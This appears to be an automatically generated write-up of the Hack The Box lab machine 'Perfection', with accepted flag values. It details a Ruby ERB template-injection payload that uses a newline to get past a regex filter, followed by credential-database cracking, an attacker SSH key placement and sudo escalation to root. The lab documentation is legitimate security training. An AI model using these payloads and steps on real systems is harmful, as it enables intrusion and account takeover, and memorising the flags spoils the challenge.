# Perfection (HTB machine 590)

- **Difficulty** 35 (Easy), Linux
- **Started** 2026-11-26T16:55:02Z, IP `10.129.229.121`
- **ArTeX task** 53
- **User flag** `4436efc42ea66ff324883a14b62c9722` — accepted
- **Root flag** `51a31971bbb592a11c98edbed334ccf9` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 155 blobs referencing `10.129.229.121`.
- ArTeX task `53`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Ruby ERB server-side template injection in category1-5 parameters (newline bypass of regex filter) leading to RCE as susan (finding #102, `ssti`)
  - **high** — Unsalted SHA-256 credentials in world-readable Migration DB enable susan password recovery, and susan has sudo (ALL:ALL) → root (finding #103, `privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.229.121 ("perfection"), HTTP 80 (nginx reverse proxy) → Ruby WEBrick 1.7.0 / Sinatra app on 127.0.0.1:3000. (finding #102)
- Endpoint: POST /weighted-grade-calc. (finding #102)
- Parameters: category1, category2, category3, category4, category5 — all five share the same regex check and are concatenated into the same ERB template, so all five are equally injectable (only category1 was exercised). (finding #102)
- Source: /home/susan/ruby_app/main.rb (the post '/weighted-grade-calc' block). (finding #102)
- Constraint on exploitation: weight1..weight5 must sum to exactly 100 and each of grade*/weight* must match /^(?:100 | \d{1,2})$/, which is trivially satisfied with 100/100 on one row and 0/0 on the rest. (finding #102)
- Host: 10.129.229.121 (HTB *Perfection*, Linux), services 22/tcp (OpenSSH) and 80/tcp (Sinatra/WEBrick app, the foothold used here). (finding #103)
- Sensitive asset: /home/susan/Migration/pupilpath_credentials.db, table users (id INTEGER PRIMARY KEY, name TEXT, password TEXT), 5 rows. (finding #103)
- Account: susan (uid 1001, member of group sudo), password <password omitted> (finding #103)
- Authorization surface: /etc/sudoers (or equivalent) granting susan (ALL : ALL) ALL on perfection. (finding #103)
- Side effects of exploitation: /home/susan/.ssh/authorized_keys was created/replaced (mode 600) to place an attacker key; the database was read only. (finding #103)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #102 (high, `ssti`) — Ruby ERB server-side template injection in category1-5 parameters (newline bypass of regex filter) leading to RCE as susan**
- **Enumeration / affected scope:** (1) Asset: 10.129.229.121 ("perfection"), HTTP 80 (nginx reverse proxy) → Ruby WEBrick 1.7.0 / Sinatra app on 127.0.0.1:3000. (2) Endpoint: POST /weighted-grade-calc. (3) Parameters: category1, category2, category3, category4, category5 — all five share the same regex check and are concatenated into the same ERB template, so all five are equally injectable (only category1 was exercised). (4) Source: /home/susan/ruby_app/main.rb (the post '/weighted-grade-calc' block). (5) Constraint on exploitation: weight1..weight5 must sum to exactly 100 and each of grade*/weight* must match /^(?:100 | \d{1,2})$/, which is trivially satisfied with 100/100 on one row and 0/0 on the rest.
- **Attack path:** The POST /weighted-grade-calc handler of the "Weighted Grade Calculator" Sinatra app builds an ERB template by string-concatenating the user-supplied category1–category5 values and renders it with ERB.new(...).result(binding). Its only defence is params[:categoryN] =~ /^[a-zA-Z0-9\/ ]+$/; because Ruby's $ matches at a line end (and =~ succeeds if the *first line* matches), prefixing the payload with a newline lets arbitrary Ruby be injected and executed in the server process — i.e. remote code execution as user susan (uid 1001).
- **Key reproduction steps:** (1) Control (baseline renders correctly). Send category1=N/A, grade1=100, weight1=100, all other rows N/A/0/0: $ curl -s --noproxy '*' -X POST http://10.129.229.121/weighted-grade-calc \ Your total grade is 100%<p>N/A: 100%</p>... (2) Negative control (filter works only when the payload starts at line 1). Send category1=<%=7*7%> → response body contains Malicious input blocked. (3) Bypass the filter with a leading newline. Send category1 = "N/A\n<%= 7*7 %>" (note the literal newline inside the value; --data-urlencode preserves it): $ curl -s --noproxy '*' -X POST http://10.129.229.121/weighted-grade-calc \ Your total grade is 100%<p>N/A 49: 100%</p>... (4) Confirm code execution and read the flag with category1 = "x\n<%= id %>" and category1 = "x\n<%= File.read('/home/susan/user.txt') %>" (see PoC below). Expected outputs: uid=1001(susan) gid=1001(susan) groups=1001(susan),27(sudo) and <hex omitted>.
- **Outcome / measured impact:** Filter-bypass rate: 2 of 3 payload variants tested bypassed the category1 regex filter and were evaluated. N/A\n<%= 7*7 %> and N/A\n<%=7*7%> rendered 49; the identical payload without the leading newline (<%=7*7%>) rendered Malicious input blocked — proving the newline is the bypass, not a formatting artefact. 3 distinct Ruby expressions executed in one session: Dir.entries('/home') → ["susan", "..", "."]; id → uid=1001(susan) gid=1001(susan) groups=1001(susan),27(sudo); File.read('/home/susan/user.txt') → <hex omitted>. 1 of 1 targeted file reads succeeded: the 33-character body returned matches the size/permissions of /home/susan/user.txt (-rw-r----- root susan 33 … user.txt) and is the machine's user flag. OS-level command execution confirmed (id, hostname → perfection, ls -la, cat /etc/crontab, ps, find all returned real output through the same channel). Proof basis: executed live against 10.129.229.121 (end-to-end HTTP POST → rendered output). No HTTP traffic bindings were captured for this finding (automatic binding was off and the requests were piped through awk/printf one-liners), so the quotes below are taken verbatim from the recorded Bash tool output of the exploitation steps; no request/response was fabricated.

**Finding #103 (high, `privilege-escalation`) — Unsalted SHA-256 credentials in world-readable Migration DB enable susan password recovery, and susan has sudo (ALL:ALL) → root**
- **Enumeration / affected scope:** (1) Host: 10.129.229.121 (HTB *Perfection*, Linux), services 22/tcp (OpenSSH) and 80/tcp (Sinatra/WEBrick app, the foothold used here). (2) Sensitive asset: /home/susan/Migration/pupilpath_credentials.db, table users (id INTEGER PRIMARY KEY, name TEXT, password TEXT), 5 rows. (3) Account: susan (uid 1001, member of group sudo), password <password omitted> (4) Authorization surface: /etc/sudoers (or equivalent) granting susan (ALL : ALL) ALL on perfection. (5) Side effects of exploitation: /home/susan/.ssh/authorized_keys was created/replaced (mode 600) to place an attacker key; the database was read only.
- **Attack path:** On the HTB host perfection (10.129.229.121), the file /home/susan/Migration/pupilpath_credentials.db — an SQLite database inside the home directory of the low-privileged account that runs the web application — is readable by that account and stores credentials as unsalted, single-round SHA-256. Because susan is also in the sudo group with (ALL : ALL) ALL, recovering her password from the readable hash turns an unprivileged web foothold into full root (uid=0, /root/root.txt read).
- **Key reproduction steps:** (1) Get a foothold as susan. The web app's POST /weighted-grade-calc builds ERB from category1; a leading newline defeats the ^[a-zA-Z0-9\/ ]+$ check because Ruby $ matches end-of-line (see finding #102). This executes shell commands as susan: printf 'x\n<%%= id %%>' > payload.txt curl -s --noproxy '*' -X POST http://10.129.229.121/weighted-grade-calc \ Expected: response body contains uid=1001(susan) ... groups=1001(susan),27(sudo). (2) Read the credential DB as susan (works because the file is readable by the app account): sqlite3 /home/susan/Migration/pupilpath_credentials.db \ ".schema" "select * from users;" (3) Recover susan's password by hashing the policy candidate and comparing with the stored value: python3 -c "import hashlib;print(hashlib.sha256(b'<password omitted>').hexdigest())" # <hex omitted> (== row id 1) (4) Log in over SSH with the recovered password (no ssh binary was available on the attack host; use Python/paramiko, or the normal ssh susan@10.129.229.121). (5) Escalate with sudo (password is fed via -S): sudo -S -l # "User susan may run the following commands on perfection: (ALL : ALL) ALL" sudo -S id # uid=0(root) gid=0(root) groups=0(root) sudo -S cat /root/root.txt
- **Outcome / measured impact:** 1 of 5 hashes in the users table was recovered (Susan Miller). The other 4 (Tina Smith, Harry Tyler, David Lawrence, Stephen Locke) were not cracked. The recovery was not from a generic wordlist: 14,343,391 rockyou words were tested as sha256(word), plus +LF/+CRLF, capitalize/upper/title, and name-salted / name+digit variants — 0 matches. The matching candidate was policy-shaped (<username>_nasus_<digits>): sha256("<password omitted>") equals the stored value exactly (1 of 1 candidate match). Root reach: sudo -S id → uid=0(root) gid=0(root) groups=0(root); sudo -S cat /root/root.txt → <hex omitted> (33 bytes written to the session flag file). Proof basis: executed live against 10.129.229.121 (DB read as susan, hash computed locally, SSH password auth, sudo commands).

### Privilege escalation

- **Finding #103 (high) — Unsalted SHA-256 credentials in world-readable Migration DB enable susan password recovery, and susan has sudo (ALL:ALL) → root:** On the HTB host perfection (10.129.229.121), the file /home/susan/Migration/pupilpath_credentials.db — an SQLite database inside the home directory of the low-privileged account that runs the web application — is readable by that account and stores credentials as unsalted, single-round SHA-256. Because susan is also in the sudo group with (ALL : ALL) ALL, recovering her password from the readable hash turns an unprivileged web foothold into full root (uid=0, /root/root.txt read).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 590).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=53` has status `done`, completed `2026-11-26T17:07:02.380846+00:00`.
- Findings recorded for this task: 2 (finding IDs #102, #103).

### Source references

- Queue entry: `notes/queue.json` (id 590, slug `perfection-590`, state `solved`, retired `true`).
- Task record: `data/tasks/53/` (26 files; task name `HTB Perfection (10.129.229.121)`).
- Local ARTEX task DB findings: #102, #103.
- Captured transcripts: `data/transcripts/conv-103.jsonl`, `data/transcripts/conv-104.jsonl`, `data/transcripts/exp53-planner.jsonl`, `data/transcripts/exp53-worker-i699.jsonl`, `data/transcripts/exp53-worker-i706.jsonl`, `data/transcripts/exp53-worker-i707.jsonl`, `data/transcripts/exp53-worker-i708.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 155 blobs referencing `10.129.229.121`.
- Historical ARTEX run log: `.work/logs/box-590.log` (main checkout).
